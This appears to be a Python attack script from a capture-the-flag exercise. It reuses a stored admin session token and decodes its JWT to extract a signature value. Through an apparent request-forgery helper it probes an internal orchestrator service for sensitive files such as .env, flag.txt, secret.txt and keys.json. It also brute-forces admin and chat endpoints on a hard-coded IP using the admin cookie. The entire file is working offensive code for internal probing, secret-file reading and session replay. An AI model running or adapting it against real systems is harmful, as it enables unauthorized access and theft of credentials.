import sys,time,json,base64,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
SIG=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))["adm_sig"]
OP=token("operator")
print("== orchestrator /assets filenames ==", flush=True)
for name in ["app.py","main.py","server.py","routes.py","views.py","orchestrator.py","app.json","config.json","package.json",".env","flag.txt","flag","secret","secret.txt","internal-app.js","internal-app.js.map","app.js.map.bak","index.html","keys.json","invite.js","renderer.py"]:
    st,b=probe("http://orchestrator:9000/assets/"+name, OP)
    if '"status":404' not in b and "404 Not Found" not in b:
        print("ASSET HIT",name,st,b[:200],flush=True)
    time.sleep(0.45)
print("== adm_sig path extras on edge ==", flush=True)
for p in [f"/adm/{SIG}",f"/adm_sig/{SIG}",f"/api/adm_sig/{SIG}",f"/grant/{SIG}",f"/access/{SIG}",f"/enter/{SIG}",f"/session/{SIG}",f"/room/access/{SIG}",f"/room/enter/{SIG}",f"/decisions/enter/{SIG}",f"/backoffice/enter/{SIG}",f"/api/grant/{SIG}",f"/api/access/{SIG}",f"/api/enter/{SIG}",f"/api/session/{SIG}"]:
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=10) as r: st=r.status; body=r.read(300)
    except urllib.error.HTTPError as e: st=e.code; body=e.read(300)
    except Exception as e: st=-1; body=str(e)[:80].encode()
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("SIG HIT",st,p[:60],body[:200],flush=True)
    time.sleep(0.5)
print("== chat/channel paths on edge ==", flush=True)
for p in ["/chat","/chat/","/chat/room","/chat/decisions","/chat/backoffice","/chat/room/decisions","/api/chat","/api/chat/room","/api/chat/decisions","/channels","/api/channels","/channel","/api/channel","/messages","/api/messages","/api/v4/users/me","/api/v4/teams","/api/v4/channels","/boards","/board/decisions","/api/board","/api/board/decisions","/council/room"]:
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=10) as r: st=r.status; body=r.read(300)
    except urllib.error.HTTPError as e: st=e.code; body=e.read(300)
    except Exception as e: st=-1; body=str(e)[:80].encode()
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("CHAT HIT",st,p,body[:200],flush=True)
    time.sleep(0.5)
print("DONE")
